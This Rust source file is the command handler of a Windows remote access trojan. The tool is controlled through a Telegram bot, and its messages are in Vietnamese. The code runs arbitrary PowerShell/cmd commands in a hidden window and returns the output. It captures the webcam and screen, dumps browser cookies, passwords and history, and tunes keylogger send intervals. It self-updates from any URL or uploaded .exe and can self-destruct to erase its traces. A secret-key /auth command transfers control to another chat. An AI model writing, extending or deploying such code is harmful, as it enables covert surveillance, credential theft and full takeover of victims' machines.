//! Telegram command router + long-poll loop (mirrors `execute_command` / `poll_telegram`).

use crate::browser;
use crate::config;
use crate::globals;
use crate::media;
use crate::screenshot;
use crate::state;
use crate::storage;
use crate::telegram;
use crate::update;
use crate::utils::{self, log_message};
use crate::webcam;
use serde_json::{json, Value};
use std::os::windows::process::CommandExt;
use std::time::Duration;

/// Keyboard used for control replies (`get_control_keyboard`).
pub fn control_keyboard() -> Value {
    json!({ "remove_keyboard": true })
}

fn send(text: &str) {
    telegram::send_text(text);
}

/// `0:00:12` style uptime, like Python's `str(datetime.now() - session_start_time)`.
fn uptime_string() -> String {
    let secs = (chrono::Local::now() - globals::g().session_start)
        .num_seconds()
        .max(0);
    format!("{}:{:02}:{:02}", secs / 3600, (secs % 3600) / 60, secs % 60)
}

/// Split a trailing `@machine` target tag off a command.
/// Only a standalone `@name` token at the end counts, so `@{...}` / emails in the
/// payload are not mistaken for a target.
fn split_target_machine(raw: &str) -> Option<(String, String)> {
    let trimmed = raw.trim_end();
    if trimmed.is_empty() {
        return None;
    }
    let mut start = 0;
    for (i, ch) in trimmed.char_indices() {
        if ch.is_whitespace() {
            start = i + ch.len_utf8();
        }
    }
    let last = &trimmed[start..];
    let name = last.strip_prefix('@')?;
    if name.is_empty() {
        return None;
    }
    Some((trimmed[..start].trim().to_string(), name.to_lowercase()))
}

/// Attached document of a message as `(file_name, file_id)`.
fn document_of(message: Option<&Value>) -> Option<(String, String)> {
    let doc = message?.get("document")?;
    let file_name = doc
        .get("file_name")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    let file_id = doc.get("file_id").and_then(|v| v.as_str())?.to_string();
    Some((file_name, file_id))
}

/// Run a shell command (30s timeout) and send its combined output back to Telegram.
pub fn run_remote_shell(command: &str) -> bool {
    let mut cmd = std::process::Command::new("cmd");
    cmd.args(["/C", command])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .creation_flags(utils::CREATE_NO_WINDOW);
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            send(&format!("❌ Lỗi chạy lệnh: {}", utils::html_escape(&e.to_string())));
            return false;
        }
    };

    let mut out_pipe = child.stdout.take();
    let mut err_pipe = child.stderr.take();
    let out_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = out_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });
    let err_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = err_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });

    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {}
            Err(_) => break,
        }
        if std::time::Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }

    let stdout = out_handle.join().unwrap_or_default();
    let stderr = err_handle.join().unwrap_or_default();
    let mut output = String::from_utf8_lossy(&stdout).to_string();
    output.push_str(&String::from_utf8_lossy(&stderr));

    if output.trim().is_empty() {
        send("✅ Lệnh thực hiện xong (không có output)");
    } else {
        let safe = utils::html_escape(&utils::head(&output, 3000));
        send(&format!("<b>⚡ PowerShell Output</b>\n\n<pre>{}</pre>", safe));
    }
    true
}

/// Dispatch one incoming command (mirrors `execute_command`).
pub fn execute_command(command: &str, message: Option<&Value>) {
    let raw_cmd = command.trim().to_string();
    let my_name = state::machine_name();
    let my_lower = my_name.to_lowercase();

    // Trailing "@machine" tag: only react when it names this machine.
    let (command, target_machine) = match split_target_machine(&raw_cmd) {
        Some((rest, target)) => (rest, Some(target)),
        None => (raw_cmd.clone(), None),
    };
    if let Some(target) = &target_machine {
        if *target != my_name.to_lowercase() {
            return; // addressed to another machine
        }
    }

    let cmd = command.trim().to_lowercase();
    let first_word = cmd.split_whitespace().next().unwrap_or("").to_string();

    // A command must start with "/" (documented in /help). Plain chat text such as
    // "name is taken" must not reach the rename branch.
    if !cmd.starts_with('/') {
        if [
            "webcam", "browser", "clear", "list", "status", "update", "interval", "name",
            "pause", "resume", "destruct", "debug", "ps", "screen", "help", "start",
        ]
        .contains(&first_word.as_str())
        {
            send(&format!(
                "❓ Thiếu dấu <code>/</code> ở đầu lệnh: <code>/{}</code>",
                utils::html_escape(&utils::head(&raw_cmd, 100))
            ));
        }
        return;
    }
    // Branch on the first word without the leading "/" so /names or /updater do not
    // match /name or /update.
    let head_verb = first_word.trim_start_matches('/').to_string();

    match cmd.as_str() {
        "/webcam" | "webcam" => {
            send("📷 Đang chụp webcam...");
            match webcam::take_webcam() {
                Some(path) => {
                    media::send_bundled(&[path], "📷 Webcam Captured");
                }
                None => send("❌ Không tìm thấy webcam hoặc lỗi"),
            }
            return;
        }
        "/browser" | "browser" => {
            std::thread::spawn(|| browser::run_browser_dump());
            return;
        }
        "/clear" | "clear" => {
            storage::clear_folder();
            send("🗑️ Đã xóa log và ảnh");
            return;
        }
        "/list" | "list" => {
            let machine = state::machine_name();
            let my_lower = machine.to_lowercase();
            let kb = json!({
                "inline_keyboard": [[{
                    "text": format!("💻 {}", machine),
                    "callback_data": format!("status @{}", my_lower)
                }]]
            });
            telegram::send_text_markup("Thiết bị đang hoạt động:", &kb);
            return;
        }
        "/status" | "status" => {
            let machine = state::machine_name();
            let my_lower = machine.to_lowercase();
            let paused = globals::is_paused();
            let status_str = if paused {
                "⏸️ Đang tạm dừng"
            } else {
                "🟢 Đang hoạt động"
            };
            let pause_btn = if paused {
                json!({"text": "▶️ Tiếp tục", "callback_data": format!("resume @{}", my_lower)})
            } else {
                json!({"text": "⏸️ Tạm dừng", "callback_data": format!("pause @{}", my_lower)})
            };
            let kb = json!({
                "inline_keyboard": [
                    [
                        {"text": "📷 Webcam", "callback_data": format!("webcam @{}", my_lower)},
                        {"text": "🔍 Trình duyệt", "callback_data": format!("browser @{}", my_lower)},
                        {"text": "🗑️ Xóa logs", "callback_data": format!("clear @{}", my_lower)}
                    ],
                    [
                        {"text": "⏱️ Intervals", "callback_data": format!("interval @{}", my_lower)},
                        pause_btn,
                        {"text": "🏷️ Đổi tên", "callback_data": format!("name @{}", my_lower)}
                    ],
                    [
                        {"text": "🔄 Cập nhật", "callback_data": format!("update @{}", my_lower)},
                        {"text": "💥 Tự hủy", "callback_data": format!("destruct @{}", my_lower)}
                    ],
                    [
                        {"text": "🐛 Đọc Debug", "callback_data": format!("debug @{}", my_lower)},
                        {"text": "PS", "callback_data": format!("ps @{}", my_lower)}
                    ]
                ]
            });
            telegram::send_text_markup(
                &format!(
                    "<b>✅ Trạng thái [{}]</b>\n{}\nThời gian chạy: {}",
                    utils::html_escape(&machine),
                    status_str,
                    uptime_string()
                ),
                &kb,
            );
            return;
        }
        _ => {}
    }

    // /pause and /resume flip the monitoring flag in memory and in state.json.
    match cmd.as_str() {
        "/pause" | "pause" => {
            globals::set_paused(true);
            state::update_state(|s| {
                s.insert("paused".into(), json!(true));
            });
            send("⏸️ Đã tạm dừng hoạt động giám sát (keylog, chụp màn hình).");
            return;
        }
        "/resume" | "resume" => {
            globals::set_paused(false);
            state::update_state(|s| {
                s.insert("paused".into(), json!(false));
            });
            send("▶️ Đã tiếp tục hoạt động giám sát.");
            return;
        }
        _ => {}
    }

    if head_verb == "update" {
        let parts: Vec<&str> = command.trim().split_whitespace().collect();
        if parts.len() == 2 {
            // Command syntax: /update <download_url>
            update::self_update(parts[1].trim());
        } else if let Some((file_name, file_id)) = document_of(message) {
            if file_name.to_lowercase().ends_with(".exe") {
                send("🔄 Đang cập nhật .exe...");
                update::self_update(&file_id);
            }
        } else {
            send(&format!(
                "<b>🔄 Hướng dẫn cập nhật .exe (Hỗ trợ file > 20MB):</b>\n\n\
                 <b>Cách 1 (Dưới 20MB):</b> Gửi trực tiếp file <code>.exe</code> vào đây với chú thích:\n\
                 <code>/update @{my}</code>\n\n\
                 <b>Cách 2 (Trên 20MB - Lên đến 100MB):</b> Tải file <code>.exe</code> lên một trang \
                 lưu trữ (như Gofile, Mediafire, DropBox, hoặc GitHub) và lấy link tải trực tiếp \
                 (Direct Link), sau đó gửi lệnh:\n\
                 <code>/update &lt;link_tải_trực_tiếp&gt; @{my}</code>",
                my = utils::html_escape(&my_name.to_lowercase())
            ));
        }
        return;
    }

    if head_verb == "interval" {
        let parts: Vec<&str> = command.trim().split_whitespace().collect();
        if parts.len() == 1 {
            let st = state::load_state();
            let current_sc = state::get_u64(&st, "screenshot_interval", 30);
            let current_kl = state::get_u64(&st, "keylog_send_interval", 120);
            let current_ob = state::get_u64(&st, "outbox_retry_interval", 60);
            send(&format!(
                "⏱️ <b>INTERVAL HIỆN TẠI</b>\n\
                 • Chụp màn hình (screenshot): {} giây\n\
                 • Gửi keylog định kỳ (keylog): {} giây\n\
                 • Thử lại outbox (outbox): {} giây\n\n\
                 <b>Cú pháp cài đặt:</b>\n\
                 <code>/interval &lt;loại&gt; &lt;giây&gt;</code>\n\
                 Ví dụ: <code>/interval screenshot 60</code>",
                current_sc, current_kl, current_ob
            ));
        } else if parts.len() == 3 {
            let category = parts[1].to_lowercase();
            match parts[2].parse::<i64>() {
                Ok(seconds) => {
                    if seconds <= 0 {
                        send("❌ Số giây phải lớn hơn 0");
                    } else {
                        let seconds = seconds as u64;
                        if ["screenshot", "sc", "snap"].contains(&category.as_str()) {
                            globals::set_screenshot_interval(seconds);
                            state::update_state(|s| {
                                s.insert("screenshot_interval".into(), json!(seconds));
                            });
                            send(&format!(
                                "✅ Đã cập nhật screenshot interval thành: {} giây",
                                seconds
                            ));
                        } else if ["keylog", "kl", "log"].contains(&category.as_str()) {
                            globals::set_keylog_send_interval(seconds);
                            state::update_state(|s| {
                                s.insert("keylog_send_interval".into(), json!(seconds));
                            });
                            send(&format!(
                                "✅ Đã cập nhật keylog interval thành: {} giây",
                                seconds
                            ));
                        } else if ["outbox", "ob", "retry"].contains(&category.as_str()) {
                            globals::set_outbox_retry_interval(seconds);
                            state::update_state(|s| {
                                s.insert("outbox_retry_interval".into(), json!(seconds));
                            });
                            send(&format!(
                                "✅ Đã cập nhật outbox retry interval thành: {} giây",
                                seconds
                            ));
                        } else {
                            send(
                                "❌ Loại interval không hợp lệ. Chọn: screenshot, keylog, hoặc outbox",
                            );
                        }
                    }
                }
                Err(_) => send("❌ Số giây phải là một số nguyên hợp lệ"),
            }
        } else {
            send("❌ Sai cú pháp. Sử dụng: <code>/interval &lt;loại&gt; &lt;giây&gt;</code>");
        }
        return;
    }

    if head_verb == "name" {
        let mut it = command.trim().splitn(2, char::is_whitespace);
        let _first = it.next().unwrap_or("");
        let rest = it.next().map(|s| s.trim().to_string());
        match rest {
            None => {
                send(&format!(
                    "🏷️ <b>TÊN MÁY HIỆN TẠI:</b> <code>{}</code>\n\n\
                     Cú pháp đặt tên mới: <code>/name &lt;tên_mới&gt;</code>",
                    utils::html_escape(&state::machine_name())
                ));
            }
            Some(new_name) => {
                if new_name.is_empty() {
                    send("❌ Tên máy không được để trống");
                } else {
                    state::update_state(|s| {
                        s.insert("machine_name".into(), json!(new_name));
                    });
                    send(&format!(
                        "✅ Đã đổi tên máy thành: <code>{}</code>",
                        utils::html_escape(&new_name)
                    ));
                }
            }
        }
        return;
    }

    if head_verb == "destruct" {
        let parts: Vec<&str> = command.trim().split_whitespace().collect();
        if parts.len() == 2 && parts[1].to_uppercase() == "Y" {
            update::self_destruct();
        } else {
            send(&format!(
                "<b>⚠️ CẢNH BÁO TỰ HỦY [{my}]</b>\n\n\
                 Hành động này sẽ xóa sạch toàn bộ file chạy, registry khởi động và dữ liệu tạm \
                 của thiết bị.\n\n\
                 Để xác nhận tự hủy, vui lòng gõ đúng cú pháp:\n\
                 <code>/destruct Y @{my}</code>",
                my = utils::html_escape(&my_lower)
            ));
        }
        return;
    }

    if head_verb == "debug" {
        let log_file = utils::debug_log();
        match std::fs::read_to_string(&log_file) {
            Ok(text) => {
                let lines: Vec<&str> = text.lines().collect();
                let last = if lines.len() > 50 {
                    &lines[lines.len() - 50..]
                } else {
                    &lines[..]
                };
                let mut content = last.join("\n").trim().to_string();
                if content.is_empty() {
                    content = "(Debug log hiện tại đang trống)".to_string();
                }
                if content.len() > 3500 {
                    content = utils::tail(&content, 3500);
                }
                send(&format!(
                    "<b>🐛 DEBUG LOG [{}] (50 dòng gần nhất):</b>\n<pre>{}</pre>",
                    utils::html_escape(&my_name),
                    utils::html_escape(&content)
                ));
            }
            Err(_) => {
                if std::path::Path::new(&log_file).exists() {
                    send("❌ Lỗi đọc debug log");
                } else {
                    send("❌ Chưa có tệp debug.log nào được tạo.");
                }
            }
        }
        return;
    }

    if head_verb == "ps" || head_verb == "powershell" || head_verb == "!ps" {
        let actual_cmd = command
            .splitn(2, ' ')
            .nth(1)
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        if actual_cmd.is_empty() {
            send(&format!(
                "<b>⚡ Hướng dẫn chạy lệnh PowerShell trên [{my}]:</b>\n\n\
                 Gửi lệnh theo cú pháp:\n\
                 <code>/ps &lt;lệnh_powershell&gt; @{my}</code>\n\n\
                 Ví dụ:\n\
                 <code>/ps Get-Process @{my}</code>\n\
                 <code>/ps Get-Service @{my}</code>\n\n\
                 Chạy được cả lệnh CMD quen thuộc:\n\
                 <code>/ps ipconfig @{my}</code>\n\
                 <code>/ps dir C:\\ @{my}</code>",
                my = utils::html_escape(&my_lower)
            ));
        } else {
            run_remote_shell(&format!("powershell -Command {}", actual_cmd));
        }
        return;
    }

    match cmd.as_str() {
        "/screen" | "screen" => {
            match screenshot::capture_all_screens() {
                Some(path) if std::path::Path::new(&path).exists() => {
                    media::send_bundled(&[path], "📸 Ảnh chụp màn hình");
                }
                _ => send("❌ Không chụp được màn hình"),
            }
            return;
        }
        "/help" | "help" | "/start" | "start" => {
            let help_text = "<b>Lệnh điều khiển từ xa:</b>\n\
                 /webcam - Chụp webcam\n\
                 /browser - Trích xuất dữ liệu trình duyệt (cookie, password, history...) và gửi file zip\n\
                 /clear - Xóa dữ liệu\n\
                 /status - Trạng thái\n\
                 /interval - Cấu hình thời gian gửi/chụp\n\
                 /name - Xem/Đặt tên cho máy\n\
                 /pause - Tạm dừng giám sát\n\
                 /resume - Tiếp tục giám sát\n\
                 /screen - Chụp màn hình ngay\n\
                 /ps &lt;command&gt; - Chạy lệnh PowerShell (CMD)\n\
                 /destruct - Tự hủy tool và xóa dấu vết\n\
                 /help - Danh sách lệnh";
            telegram::send_text_markup(help_text, &control_keyboard());
            return;
        }
        _ => {}
    }

    // Unknown command: only answer when the message really looks like a command
    // attempt, so ordinary chat text does not trigger an "invalid command" reply.
    let known_verbs = [
        "webcam", "browser", "clear", "status", "interval", "name", "pause", "resume",
        "destruct", "debug", "help", "list", "auth", "update", "ps", "screen", "start",
    ];
    let first_word = raw_cmd
        .split_whitespace()
        .next()
        .unwrap_or("")
        .trim_start_matches('/')
        .to_lowercase();
    if raw_cmd.starts_with('/') || known_verbs.contains(&first_word.as_str()) {
        send(&format!(
            "❓ Lệnh không hợp lệ: <code>{}</code>\nGõ /help để xem danh sách lệnh.",
            utils::html_escape(&utils::head(&raw_cmd, 100))
        ));
    }
}

/// Acknowledge a callback query so Telegram stops the button spinner.
pub fn answer_callback_query(callback_query_id: &str) {
    let url = telegram::api("answerCallbackQuery");
    let _ = globals::g()
        .http
        .post(&url)
        .timeout(Duration::from_secs(10))
        .json(&json!({ "callback_query_id": callback_query_id }))
        .send();
}

/// String form of a Telegram numeric id (chat / user).
fn id_string(v: Option<&Value>) -> String {
    match v {
        Some(Value::Number(n)) => n.to_string(),
        Some(Value::String(s)) => s.clone(),
        _ => String::new(),
    }
}

/// `/auth <secret_key>`: hand control to a different chat (brute-force limited).
fn handle_auth(sender_chat_id: &str, candidate: &str) {
    let matched = {
        let _guard = globals::g().auth_lock.lock().unwrap();
        let mut failed = globals::g().auth_failed.lock().unwrap();
        if *failed >= globals::MAX_AUTH_ATTEMPTS {
            return; // too many wrong guesses – ignore until restart
        }
        let ok = utils::ct_eq(candidate, config::SECRET_KEY);
        if ok {
            *failed = 0;
        } else {
            *failed += 1;
        }
        ok
    };
    if matched {
        globals::set_chat_id(sender_chat_id);
        state::update_state(|s| {
            s.insert("chat_id".into(), json!(sender_chat_id));
        });
        telegram::send_text(
            "✅ Đã xác thực thành công và chuyển toàn bộ quyền điều khiển sang tài khoản này.",
        );
    } else {
        log_message("Rejected /auth attempt with wrong secret key");
    }
}

/// Long-poll the Bot API and dispatch updates (mirrors `poll_telegram`).
pub fn poll_telegram() {
    let mut offset = state::get_u64(&state::load_state(), "telegram_offset", 0);

    // A fresh install (offset 0) would otherwise replay every queued update; jump to the
    // newest one so commands from before this launch are not executed.
    if offset == 0 {
        let url = format!("{}?offset=-1&limit=1", telegram::api("getUpdates"));
        match globals::g()
            .http
            .get(&url)
            .timeout(Duration::from_secs(10))
            .send()
            .and_then(|r| r.json::<Value>())
        {
            Ok(resp) => {
                if let Some(update_id) = resp
                    .get("result")
                    .and_then(|r| r.get(0))
                    .and_then(|u| u.get("update_id"))
                    .and_then(|v| v.as_u64())
                {
                    offset = update_id + 1;
                    state::update_state(|s| {
                        s.insert("telegram_offset".into(), json!(offset));
                    });
                }
            }
            Err(e) => log_message(&format!("Error clearing initial updates: {}", e)),
        }
    }

    loop {
        let url = format!(
            "{}?offset={}&timeout=10",
            telegram::api("getUpdates"),
            offset
        );
        let resp: Value = match globals::g()
            .http
            .get(&url)
            .timeout(Duration::from_secs(15))
            .send()
            .and_then(|r| r.json::<Value>())
        {
            Ok(v) => v,
            Err(e) => {
                log_message(&format!("Error in poll_telegram: {}", e));
                std::thread::sleep(Duration::from_secs(5));
                continue;
            }
        };

        let updates = match resp.get("result").and_then(|r| r.as_array()) {
            Some(arr) => arr.clone(),
            None => {
                std::thread::sleep(Duration::from_secs(1));
                continue;
            }
        };

        for update in updates {
            let update_id = match update.get("update_id").and_then(|v| v.as_u64()) {
                Some(id) => id,
                None => continue,
            };
            offset = update_id + 1;
            state::update_state(|s| {
                s.insert("telegram_offset".into(), json!(offset));
            });

            let my_chat = globals::chat_id();

            if let Some(msg) = update.get("message") {
                let sender = id_string(msg.get("chat").and_then(|c| c.get("id")));

                if sender != my_chat {
                    // Only `/auth <secret_key>` can (re)authorize a different chat.
                    let text = msg
                        .get("text")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .trim()
                        .to_string();
                    let parts: Vec<&str> = text.split_whitespace().collect();
                    if parts.len() == 2
                        && (parts[0].eq_ignore_ascii_case("/auth")
                            || parts[0].eq_ignore_ascii_case("auth"))
                    {
                        handle_auth(&sender, parts[1]);
                    }
                    continue;
                }

                if let Some(text) = msg.get("text").and_then(|v| v.as_str()) {
                    execute_command(text, Some(msg));
                } else if msg.get("document").is_some() {
                    // A bare .exe upload is treated as `/update`.
                    execute_command("/update", Some(msg));
                }
            } else if let Some(cb) = update.get("callback_query") {
                let sender = id_string(cb.get("from").and_then(|f| f.get("id")));
                if sender != my_chat {
                    continue;
                }
                let cb_id = cb.get("id").and_then(|v| v.as_str()).unwrap_or("").to_string();
                let cb_data = cb.get("data").and_then(|v| v.as_str()).unwrap_or("").to_string();
                if !cb_data.is_empty() {
                    // Acknowledge immediately so the button spinner stops.
                    answer_callback_query(&cb_id);
                    // Button payloads carry the bare verb ("status @pc"); restore the
                    // leading "/" that execute_command() requires.
                    let cb_cmd = if cb_data.starts_with('/') {
                        cb_data.clone()
                    } else {
                        format!("/{}", cb_data)
                    };
                    execute_command(&cb_cmd, cb.get("message"));
                }
            }
        }
    }
}
